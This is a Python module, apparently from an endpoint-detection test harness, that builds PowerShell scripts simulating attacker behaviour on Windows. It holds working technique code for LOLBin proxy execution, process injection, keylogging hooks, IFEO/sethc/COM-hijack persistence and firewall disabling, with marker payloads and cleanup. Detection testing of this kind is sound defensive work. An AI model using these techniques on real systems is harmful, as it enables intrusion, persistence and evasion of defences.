# modules/xdr_orchestration/activities.py
#
# The 25 "advanced behaviour" payloads: real endpoint actions that are NOT Atomic
# Red Team tests, run over the same WinRM channel as the rest of the builtins.
#
# They exist because the agent's strongest detections are behavioural (BTP / BIOC),
# and the shipped stories only covered a slice of them. Each payload is a fixed,
# reviewed PowerShell script: no caller-supplied code, the only input is a validated
# `tag` (1-16 lowercase alphanumerics), every interpolated value goes through `_q`.
#
# Contract (identical to payloads.py):
#   execute(params) -> PowerShell text that prints ONE compact JSON line
#   cleanup(params) -> PowerShell text that removes what execute created
#   judge(rc, out)  -> (ok, detail); BLOCKED COUNTS AS SUCCESS (a prevented action
#                      is still the detection we came for)
#
# Artifacts live under C:\Users\Public\Downloads -- deliberately OUTSIDE the Atomic
# allow-list paths, so the agent's malware/behaviour engines evaluate them. Every
# payload that writes a file, a registry key, a service or a proxy rule removes it
# again (cleanup, and self-revert where the action must be undone immediately).
#
# Session note: builtins run under wsmprovhost (session 0). Files, registry, WMI,
# DCOM, compilers and LOLBins behave normally. Screen capture, the low-level
# keyboard hook and the wallpaper change may not produce visible output there; the
# payloads still make the API call (which is the telemetry) and report the outcome.

import base64
import hashlib
import re

from .handoff import HandoffRef

DROP_DIR = r"C:\Users\Public\Downloads"

# Kickstarter staging dir (kickstarter.py Stage-ExtraTools writes here). The staged
# payloads below run a tool from this directory and fail loudly-but-honestly when it
# is absent: "not staged" is a setup gap, not a detection.
TOOLS_DIR = r"C:\ProgramData\LogSim"
PSEXEC = TOOLS_DIR + r"\PsExec64.exe"
NMAP = TOOLS_DIR + r"\nmap\nmap.exe"
SEVENZR = TOOLS_DIR + r"\7zr.exe"
PLINK = TOOLS_DIR + r"\plink.exe"
WINPEAS = TOOLS_DIR + r"\winPEASx64.exe"
SHARPDPAPI = TOOLS_DIR + r"\SharpDPAPI.exe"
SHARPCHROME = TOOLS_DIR + r"\SharpChrome.exe"
RUBEUS = TOOLS_DIR + r"\Rubeus.exe"
SHARPHOUND = TOOLS_DIR + r"\SharpHound.exe"
CERTIFY = TOOLS_DIR + r"\Certify.exe"
WHISKER = TOOLS_DIR + r"\Whisker.exe"
PRINTSPOOFER = TOOLS_DIR + r"\PrintSpoofer64.exe"
GODPOTATO = TOOLS_DIR + r"\GodPotato-NET4.exe"
MIMIKATZ = TOOLS_DIR + r"\mimikatz.exe"

_SAFE_TAG = re.compile(r"^[a-z0-9]{1,16}$")


def _q(value) -> str:
    """PowerShell single-quoted literal (no expansion inside single quotes).
    A HandoffRef emits a runtime expression resolved from the chain state instead."""
    if isinstance(value, HandoffRef):
        return value.ps_expr()
    return "'" + str(value).replace("'", "''") + "'"


def _h() -> str:
    return "$ProgressPreference='SilentlyContinue'; $ErrorActionPreference='Continue'\n"


def _p(tag: str, name: str) -> str:
    return DROP_DIR + "\\" + f"logsim-{tag}-{name}"


def _guid(tag: str, salt: str) -> str:
    """Deterministic GUID per (tag, salt) so cleanup can rebuild the same key."""
    h = hashlib.md5(f"logsim-{salt}-{tag}".encode()).hexdigest()
    return "{" + f"{h[0:8]}-{h[8:12]}-{h[12:16]}-{h[16:20]}-{h[20:32]}" + "}"


def _rm_cleanup(paths_fn):
    """Cleanup that deletes the files/dirs `paths_fn(params)` returns."""
    def cleanup(params):
        joined = ",".join(_q(p) for p in paths_fn(params))
        return (
            "foreach ($p in @(" + joined + ")) { if (Test-Path $p) { "
            "Remove-Item -Force -Recurse $p -ErrorAction SilentlyContinue } }\n"
            "@{ removed = $true } | ConvertTo-Json -Compress\n"
        )
    return cleanup


def _reg_cleanup(keys_fn):
    """Cleanup that deletes the registry keys `keys_fn(params)` returns."""
    def cleanup(params):
        joined = ",".join(_q(k) for k in keys_fn(params))
        return (
            "foreach ($k in @(" + joined + ")) { if (Test-Path $k) { "
            "Remove-Item -Path $k -Recurse -Force -ErrorAction SilentlyContinue } }\n"
            "@{ removed = $true } | ConvertTo-Json -Compress\n"
        )
    return cleanup


def _judge(label: str):
    """Standard judge: a reported exec_error is a blocked attempt, still success."""
    def judge(rc, out):
        if not out:
            return False, f"no result from payload (rc={rc})"
        if out.get("exec_error"):
            return True, f"{label} attempted - blocked/failed ({str(out['exec_error'])[:100]})"
        return True, f"{label}: {out.get('result') or 'executed'}"
    return judge


def _sustain_enabled(params: dict) -> bool:
    """True when a reversible tamper payload should hold its change until cleanup.

    In a same-root chain the orchestrator/composer marks every action with the
    internal `__logsim_chain` flag, so tamper windows span the later chain actions
    automatically. A standalone step still self-reverts immediately unless it asks
    for `sustain` (or one of the aliases) explicitly; an explicit False in a chain
    opts back into immediate in-action revert."""
    for k in ("sustain", "defer_restore", "hold", "keep_disabled"):
        if k in params:
            return bool(params.get(k))
    return bool(params.get("__logsim_chain"))


# ══════════════════════════════════════════════════════════════════════════════
# Execution / proxy execution
# ══════════════════════════════════════════════════════════════════════════════

def _cmstp_inf_execute(params):
    tag = params["tag"]
    inf, marker = _p(tag, "cmstp.inf"), _p(tag, "cmstp.marker")
    body = (
        "[version]\r\nSignature=$chicago$\r\nAdvancedINF=2.5\r\n\r\n"
        "[DefaultInstall]\r\nRunPreSetupCommands=LogSimPre\r\n\r\n"
        "[LogSimPre]\r\n"
        f"cmd.exe /c echo cmstp-{tag}>{marker}\r\n"
    )
    return (
        _h() +
        "$inf = " + _q(inf) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'cmstp_inf'; inf = $inf }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $inf) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $inf -Value " + _q(body) + " -Encoding ASCII\n"
        # cmstp can block on a consent prompt, and session 0 cannot answer one, so
        # never -Wait: fire it, give the INF time to run, then end it.
        "try { $p = Start-Process -FilePath 'cmstp.exe' -ArgumentList '/s',$inf "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 8\n"
        "if ($p -and -not $p.HasExited) { try { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue } catch {} }\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'cmstp ran the INF RunPreSetupCommands' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _rundll32_shellexec_execute(params):
    tag = params["tag"]
    marker = _p(tag, "rundll32.marker")
    return (
        _h() +
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'rundll32_shellexec'; marker = $marker }\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "try { $p = Start-Process -FilePath 'rundll32.exe' -ArgumentList "
        "'shell32.dll,ShellExec_RunDLL','cmd.exe','/c',"
        f"('echo rundll32-{tag} > ' + $marker) "
        "-PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; "
        "$r.rc = $p.ExitCode; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'rundll32 ShellExec_RunDLL spawned the child' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _wmic_xsl_execute(params):
    tag = params["tag"]
    xsl, marker = _p(tag, "wmic.xsl"), _p(tag, "wmic.marker")
    body = (
        "<?xml version='1.0'?>\n"
        "<xsl:stylesheet version=\"1.0\" "
        "xmlns:xsl=\"http://www.w3.org/1999/XSL/Transform\" "
        "xmlns:ms=\"urn:schemas-microsoft-com:xslt\" "
        "xmlns:user=\"http://logsim.local\">\n"
        "<ms:script implements-prefix=\"user\" language=\"JScript\">\n"
        "<![CDATA[\n"
        "function run() {\n"
        "  var sh = new ActiveXObject('WScript.Shell');\n"
        f"  sh.Run('cmd.exe /c echo wmicxsl-{tag}>{marker}', 0, true);\n"
        "  return 'ok';\n"
        "}\n"
        "]]>\n"
        "</ms:script>\n"
        "<xsl:template match=\"/\"><xsl:value-of select=\"user:run()\"/></xsl:template>\n"
        "</xsl:stylesheet>\n"
    )
    return (
        _h() +
        "$xsl = " + _q(xsl) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'wmic_xsl'; xsl = $xsl }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $xsl) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $xsl -Value " + _q(body) + " -Encoding ASCII\n"
        "try { $p = Start-Process -FilePath 'wmic.exe' -ArgumentList 'process','list',('/format:' + $xsl) "
        "-PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; "
        "$r.rc = $p.ExitCode; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'wmic loaded the XSL and ran its JScript' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _certutil_decode_execute(params):
    tag = params["tag"]
    b64, bat, marker = (_p(tag, "decode.b64"), _p(tag, "decoded.bat"),
                        _p(tag, "certutil.marker"))
    return (
        _h() +
        "$b64 = " + _q(b64) + "\n"
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'certutil_decode'; payload = $bat }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        f"$script = \"@echo off`r`necho certutil-{tag}>$marker`r`n\"\n"
        "$enc = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes($script))\n"
        "Set-Content -Path $b64 -Value $enc -Encoding ASCII\n"
        "try { & certutil.exe -decode -f $b64 $bat 2>&1 | Out-Null; $r.decoded = Test-Path $bat } "
        "catch { $r.decoded = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.decoded) {\n"
        "  try { $p = Start-Process -FilePath 'cmd.exe' -ArgumentList '/c',$bat "
        "-PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; $r.rc = $p.ExitCode; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "}\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'certutil decoded the script and it ran' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _csc_compile_execute(params):
    tag = params["tag"]
    src, exe, marker = (_p(tag, "compile.cs"), _p(tag, "compiled.exe"),
                        _p(tag, "csc.marker"))
    source = (
        "using System;\n"
        "class LogSimPayload {\n"
        "  static void Main() {\n"
        '    System.IO.File.WriteAllText(@"' + marker + '", "csc-' + tag + '");\n'
        "  }\n"
        "}\n"
    )
    return (
        _h() +
        "$src = " + _q(src) + "\n"
        "$exe = " + _q(exe) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'csc_compile'; source = $src; exe = $exe }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $src) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $src -Value " + _q(source) + " -Encoding ASCII\n"
        "$csc = 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe'\n"
        "if (-not (Test-Path $csc)) { $csc = 'C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\csc.exe' }\n"
        "$r.compiler = $csc\n"
        "if (Test-Path $csc) {\n"
        "  try { $p = Start-Process -FilePath $csc -ArgumentList '/nologo',('/out:' + $exe),$src "
        "-PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; $r.rc = $p.ExitCode; $r.compiled = Test-Path $exe } "
        "catch { $r.compiled = $false; $r.exec_error = $_.Exception.Message }\n"
        "} else { $r.compiled = $false; $r.exec_error = 'csc.exe not found under .NET Framework v4' }\n"
        "if ($r.compiled) {\n"
        "  try { $p2 = Start-Process -FilePath $exe -PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; "
        "$r.executed = $true } catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "}\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'csc compiled and ran the payload' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _cscript_vbs_execute(params):
    tag = params["tag"]
    vbs, marker = _p(tag, "script.vbs"), _p(tag, "cscript.marker")
    body = (
        "Set sh = CreateObject(\"WScript.Shell\")\r\n"
        f"sh.Run \"cmd.exe /c echo cscript-{tag}>\" & Chr(34) & \"{marker}\" & Chr(34), 0, True\r\n"
    )
    return (
        _h() +
        "$vbs = " + _q(vbs) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'cscript_vbs'; script = $vbs }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $vbs) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $vbs -Value " + _q(body) + " -Encoding ASCII\n"
        "try { $p = Start-Process -FilePath 'cscript.exe' -ArgumentList '//nologo',$vbs "
        "-PassThru -WindowStyle Hidden -Wait -ErrorAction Stop; "
        "$r.rc = $p.ExitCode; $r.executed = $true } "
        "catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'cscript ran the VBScript and it spawned a child' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


# ══════════════════════════════════════════════════════════════════════════════
# Credential access
# ══════════════════════════════════════════════════════════════════════════════

_INJECT_CS = """
using System;
using System.Runtime.InteropServices;
public class LogSimInj {
  [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
  [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
  [DllImport("kernel32.dll", SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, uint s, out uint w);
  [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr f, IntPtr p, uint fl, out uint id);
  [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
  public static string Run(int pid) {
    IntPtr h = OpenProcess(0x1F0FFF, false, pid);
    if (h == IntPtr.Zero) return "OpenProcess failed: " + Marshal.GetLastWin32Error();
    IntPtr mem = VirtualAllocEx(h, IntPtr.Zero, 0x1000, 0x3000, 0x40);
    if (mem == IntPtr.Zero) { CloseHandle(h); return "VirtualAllocEx failed: " + Marshal.GetLastWin32Error(); }
    byte[] code = new byte[] { 0xC3 };
    uint written;
    if (!WriteProcessMemory(h, mem, code, 1, out written)) { CloseHandle(h); return "WriteProcessMemory failed: " + Marshal.GetLastWin32Error(); }
    uint tid;
    IntPtr th = CreateRemoteThread(h, IntPtr.Zero, 0, mem, IntPtr.Zero, 0, out tid);
    string res = (th == IntPtr.Zero) ? "CreateRemoteThread failed: " + Marshal.GetLastWin32Error()
                                     : "remote thread " + tid + " at 0x" + mem.ToInt64().ToString("X");
    if (th != IntPtr.Zero) CloseHandle(th);
    CloseHandle(h);
    return res;
  }
}
"""


def _remote_thread_inject_execute(params):
    tag = params["tag"]
    pidfile = _p(tag, "notepad.pid")
    return (
        _h() +
        "$r = [ordered]@{ technique = 'remote_thread_inject' }\n"
        "try { Add-Type -TypeDefinition " + _q(_INJECT_CS) + " -ErrorAction Stop } "
        "catch { $r.exec_error = 'Add-Type failed: ' + $_.Exception.Message }\n"
        "try {\n"
        "  $np = Start-Process -FilePath 'notepad.exe' -PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "  Set-Content -Path " + _q(pidfile) + " -Value $np.Id -Encoding ASCII\n"
        "  Start-Sleep -Seconds 2\n"
        "  $r.target_pid = $np.Id\n"
        "  $r.result = [LogSimInj]::Run($np.Id)\n"
        "  $r.injected = $r.result -like 'remote thread*'\n"
        "  try { Stop-Process -Id $np.Id -Force -ErrorAction SilentlyContinue } catch {}\n"
        "} catch { $r.injected = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _cred_store_enum_execute(params):
    return (
        _h() +
        "$r = [ordered]@{ technique = 'cred_store_enum' }\n"
        "try { $c = (& cmdkey.exe /list 2>&1 | Out-String); $r.cmdkey_lines = @($c -split \"`r?`n\" | Where-Object { $_ }).Count } "
        "catch { $r.cmdkey_lines = 0; $r.exec_error = $_.Exception.Message }\n"
        "try { $v = (& vaultcmd.exe /listcreds:\"Windows Credentials\" /all 2>&1 | Out-String); "
        "$r.vault_lines = @($v -split \"`r?`n\" | Where-Object { $_ }).Count } "
        "catch { $r.vault_lines = 0; $r.exec_error = $_.Exception.Message }\n"
        "$r.result = 'enumerated credential stores (read-only)'\n"
        "$r | ConvertTo-Json -Compress\n"
    )


_KEYBOARD_CS = """
using System;
using System.Runtime.InteropServices;
public class LogSimKB {
  private delegate IntPtr HookProc(int nCode, IntPtr wParam, IntPtr lParam);
  [DllImport("user32.dll", SetLastError=true)] private static extern IntPtr SetWindowsHookEx(int id, HookProc cb, IntPtr mod, uint tid);
  [DllImport("user32.dll")] private static extern bool UnhookWindowsHookEx(IntPtr h);
  [DllImport("user32.dll")] private static extern IntPtr CallNextHookEx(IntPtr h, int n, IntPtr w, IntPtr l);
  public static int Count = 0;
  private static HookProc _proc = Hook;
  private static IntPtr _hook = IntPtr.Zero;
  private static IntPtr Hook(int nCode, IntPtr wParam, IntPtr lParam) {
    if (nCode >= 0) { Count++; }
    return CallNextHookEx(_hook, nCode, wParam, lParam);
  }
  public static string Start() {
    _hook = SetWindowsHookEx(13, _proc, IntPtr.Zero, 0);
    return (_hook == IntPtr.Zero) ? "SetWindowsHookEx failed: " + Marshal.GetLastWin32Error() : "hooked";
  }
  public static string Stop() {
    if (_hook != IntPtr.Zero) { UnhookWindowsHookEx(_hook); _hook = IntPtr.Zero; }
    return "unhooked; events=" + Count;
  }
}
"""


def _keyboard_hook_execute(params):
    tag = params["tag"]
    log = _p(tag, "keyboard.log")
    return (
        _h() +
        "$r = [ordered]@{ technique = 'keyboard_hook' }\n"
        "try { Add-Type -AssemblyName System.Windows.Forms -ErrorAction Stop; "
        "Add-Type -TypeDefinition " + _q(_KEYBOARD_CS) +
        " -ReferencedAssemblies System.Windows.Forms -ErrorAction Stop } "
        "catch { $r.exec_error = 'Add-Type failed: ' + $_.Exception.Message }\n"
        "try {\n"
        "  $r.hook = [LogSimKB]::Start()\n"
        "  $sw = [Diagnostics.Stopwatch]::StartNew()\n"
        "  while ($sw.Elapsed.TotalSeconds -lt 15) { "
        "[System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 50 }\n"
        "  $r.stop = [LogSimKB]::Stop()\n"
        "  Set-Content -Path " + _q(log) + " -Value $r.stop -Encoding ASCII\n"
        "  $r.result = 'WH_KEYBOARD_LL installed for 15s: ' + $r.stop\n"
        "} catch { $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


# ══════════════════════════════════════════════════════════════════════════════
# Persistence
# ══════════════════════════════════════════════════════════════════════════════

def _ifeo_key(image: str) -> str:
    return ("HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\"
            f"Image File Execution Options\\{image}")


def _ifeo_payload(tag, image, label):
    marker = _p(tag, f"{label}.marker")
    key = _ifeo_key(image)
    return (
        _h() +
        "$key = " + _q(key) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = " + _q(label) + "; key = $key }\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "try {\n"
        "  New-Item -Path $key -Force | Out-Null\n"
        "  $dbg = 'cmd.exe /c echo " + label + f"-{tag}>' + $marker\n"
        "  Set-ItemProperty -Path $key -Name Debugger -Value $dbg\n"
        "  $r.debugger = $dbg\n"
        "  $r.key_set = $true\n"
        "} catch { $r.key_set = $false; $r.exec_error = $_.Exception.Message }\n"
        "try { Start-Process -FilePath " + _q(image) +
        " -PassThru -WindowStyle Hidden -ErrorAction SilentlyContinue | Out-Null } catch {}\n"
        "Start-Sleep -Seconds 3\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'IFEO debugger ran on " + image + "' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _ifeo_debugger_execute(params):
    return _ifeo_payload(params["tag"], "notepad.exe", "ifeo")


def _accessibility_backdoor_execute(params):
    return _ifeo_payload(params["tag"], "sethc.exe", "sethc")


def _active_setup_execute(params):
    tag = params["tag"]
    key = ("HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Active Setup\\"
           f"Installed Components\\{_guid(tag, 'activesetup')}")
    marker = _p(tag, "activesetup.marker")
    return (
        _h() +
        "$key = " + _q(key) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'active_setup'; key = $key }\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "try {\n"
        "  New-Item -Path $key -Force | Out-Null\n"
        "  Set-ItemProperty -Path $key -Name StubPath -Value (" + _q(f"cmd.exe /c echo activesetup-{tag}>") + " + $marker)\n"
        "  Set-ItemProperty -Path $key -Name Version -Value '1,0,0,0'\n"
        "  $r.key_set = $true\n"
        "  $r.stub = (Get-ItemProperty -Path $key -Name StubPath).StubPath\n"
        "} catch { $r.key_set = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.key_set) { $r.result = 'Active Setup StubPath registered' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _com_hijack_execute(params):
    tag = params["tag"]
    guid = _guid(tag, "com")
    sct = _p(tag, "hijack.sct")
    marker = _p(tag, "comhijack.marker")
    sct_url = "file:///" + sct.replace("\\", "/")
    body = (
        "<?XML version=\"1.0\"?>\r\n"
        "<scriptlet>\r\n"
        f"<registration progid=\"LogSim.{tag}\" classid=\"{guid}\">\r\n"
        "<script language=\"JScript\"><![CDATA[var x = 1;]]></script>\r\n"
        "</registration>\r\n"
        "<script language=\"JScript\"><![CDATA[\r\n"
        "var sh = new ActiveXObject(\"WScript.Shell\");\r\n"
        f"sh.Run(\"cmd.exe /c echo comhijack-{tag}>{marker}\", 0, true);\r\n"
        "]]></script>\r\n"
        "</scriptlet>\r\n"
    )
    return (
        _h() +
        "$sct = " + _q(sct) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$guid = " + _q(guid) + "\n"
        "$key = 'HKCU:\\Software\\Classes\\CLSID\\' + $guid + '\\InprocServer32'\n"
        "$r = [ordered]@{ technique = 'com_hijack'; clsid = $guid; key = $key }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $sct) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $sct -Value " + _q(body) + " -Encoding ASCII\n"
        "try {\n"
        "  New-Item -Path $key -Force | Out-Null\n"
        "  Set-Item -Path $key -Value 'C:\\Windows\\System32\\scrobj.dll'\n"
        "  Set-ItemProperty -Path $key -Name 'ScriptletURL' -Value " + _q(sct_url) + "\n"
        "  $r.key_set = $true\n"
        "} catch { $r.key_set = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.key_set) {\n"
        "  try { $o = [Activator]::CreateInstance([type]::GetTypeFromCLSID([guid]$guid)); "
        "$r.loaded = ($o -ne $null) } catch { $r.loaded = $false; $r.exec_error = $_.Exception.Message }\n"
        "}\n"
        "Start-Sleep -Seconds 2\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'COM scriptlet loaded and ran' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


# ══════════════════════════════════════════════════════════════════════════════
# Defense evasion
# ══════════════════════════════════════════════════════════════════════════════

_FIREWALL_HELPERS = (
    "function Get-LogSimFwState {\n"
    "  $o = [ordered]@{}\n"
    "  try {\n"
    "    foreach ($p in @(Get-NetFirewallProfile -PolicyStore ActiveStore -ErrorAction Stop)) "
    "{ $o[[string]$p.Name] = [bool]$p.Enabled }\n"
    "  } catch {\n"
    "    try {\n"
    "      $txt = (& netsh.exe advfirewall show allprofiles state 2>&1 | Out-String)\n"
    "      $cur = $null\n"
    "      foreach ($ln in ($txt -split '\\r?\\n')) {\n"
    "        if ($ln -match '^\\s*(Domain|Private|Public)\\s+Profile') { $cur = $Matches[1] }\n"
    "        elseif ($cur -and $ln -match '^\\s*(?:State\\s+)?(ON|OFF)\\s*$') "
    "{ $o[$cur] = ($Matches[1] -eq 'ON'); $cur = $null }\n"
    "      }\n"
    "    } catch {}\n"
    "  }\n"
    "  return $o\n"
    "}\n"
    "function Get-LogSimFwProfileArg([string]$name) {\n"
    "  switch ($name) {\n"
    "    'Domain' { return 'domainprofile' }\n"
    "    'Private' { return 'privateprofile' }\n"
    "    'Public' { return 'publicprofile' }\n"
    "    default { return $name.ToLowerInvariant() }\n"
    "  }\n"
    "}\n"
    "function Set-LogSimFwState($map) {\n"
    "  $ok = $true\n"
    "  foreach ($k in @($map.Keys)) {\n"
    "    $want = [bool]$map[$k]\n"
    "    $st = if ($want) { 'on' } else { 'off' }\n"
    "    $arg = Get-LogSimFwProfileArg ([string]$k)\n"
    "    $null = & netsh.exe advfirewall set $arg state $st 2>&1\n"
    "    if ($LASTEXITCODE -ne 0) { $ok = $false }\n"
    "  }\n"
    "  return $ok\n"
    "}\n"
    "function Test-LogSimFwState($map) {\n"
    "  $cur = Get-LogSimFwState\n"
    "  if ($cur.Count -eq 0) { return $false }\n"
    "  foreach ($k in @($map.Keys)) {\n"
    "    if (-not $cur.Contains($k)) { return $false }\n"
    "    if ([bool]$cur[$k] -ne [bool]$map[$k]) { return $false }\n"
    "  }\n"
    "  return $true\n"
    "}\n"
)


def _firewall_disable_execute(params):
    tag = params["tag"]
    state = _p(tag, "firewall.state.json")
    sustain = "$true" if _sustain_enabled(params) else "$false"
    return (
        _h() +
        _FIREWALL_HELPERS +
        "$state = " + _q(state) + "\n"
        "$sustain = " + sustain + "\n"
        "$r = [ordered]@{ technique = 'firewall_disable'; state_file = $state }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $state) | Out-Null\n"
        "$orig = Get-LogSimFwState\n"
        "$captured = ($orig.Count -gt 0)\n"
        "$r.original_captured = $captured\n"
        "if ($captured) {\n"
        "  $r.original = [ordered]@{}\n"
        "  foreach ($k in @($orig.Keys)) { $r.original[$k] = [bool]$orig[$k] }\n"
        "}\n"
        "if (-not $captured) {\n"
        "  $r.disabled = $false; $r.changed = $false; $r.restore_deferred = $false\n"
        "  $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.exec_error = 'could not read firewall profile state; not modified'\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "if (-not (@($orig.Values) -contains $true)) {\n"
        "  $r.disabled = $true; $r.changed = $false; $r.restore_deferred = $false\n"
        "  $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.result = 'firewall profiles already off; no change made'\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "$stateSaved = $false\n"
        "try {\n"
        "  $stateObj = [ordered]@{ technique = 'firewall_disable'; original = $orig; "
        "captured_at = (Get-Date).ToString('o') }\n"
        "  $stateObj | ConvertTo-Json -Depth 8 -Compress | "
        "Set-Content -Path $state -Encoding ASCII -ErrorAction Stop\n"
        "  $stateSaved = Test-Path $state\n"
        "} catch { $r.state_error = $_.Exception.Message }\n"
        "$out = ''\n"
        "$r.apply_rc = -1\n"
        "try {\n"
        "  $out = (& netsh.exe advfirewall set allprofiles state off 2>&1 | Out-String)\n"
        "  $r.apply_rc = $LASTEXITCODE\n"
        "} catch { $r.apply_error = $_.Exception.Message }\n"
        "$curAfter = Get-LogSimFwState\n"
        "$r.all_disabled = ($curAfter.Count -gt 0) -and (-not (@($curAfter.Values) -contains $true))\n"
        "$r.changed = -not (Test-LogSimFwState $orig)\n"
        "$r.disabled = [bool]$r.changed\n"
        "if (-not $r.changed) {\n"
        "  if (Test-Path $state) { Remove-Item -Force $state -ErrorAction SilentlyContinue }\n"
        "  $r.restore_deferred = $false; $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.result = 'firewall disable blocked or made no change'\n"
        "  if ($r.apply_rc -ne 0) { $r.exec_error = $out.Trim() }\n"
        "} elseif ($sustain -and $stateSaved) {\n"
        "  $r.restore_deferred = $true; $r.cleanup_needed = $true; $r.reverted = $false\n"
        "  $r.result = 'firewall disabled; original profile state held until cleanup'\n"
        "} else {\n"
        "  $ok = Set-LogSimFwState $orig\n"
        "  $verified = Test-LogSimFwState $orig\n"
        "  $r.reverted = [bool]($ok -and $verified)\n"
        "  if ($r.reverted) {\n"
        "    if (Test-Path $state) { Remove-Item -Force $state -ErrorAction SilentlyContinue }\n"
        "    $r.restore_deferred = $false; $r.cleanup_needed = $false\n"
        "    $r.result = 'firewall disabled then restored to original profile state'\n"
        "  } else {\n"
        "    $r.restore_deferred = $false; $r.cleanup_needed = $true\n"
        "    $r.restore_error = 'failed to restore original firewall state; cleanup will retry'\n"
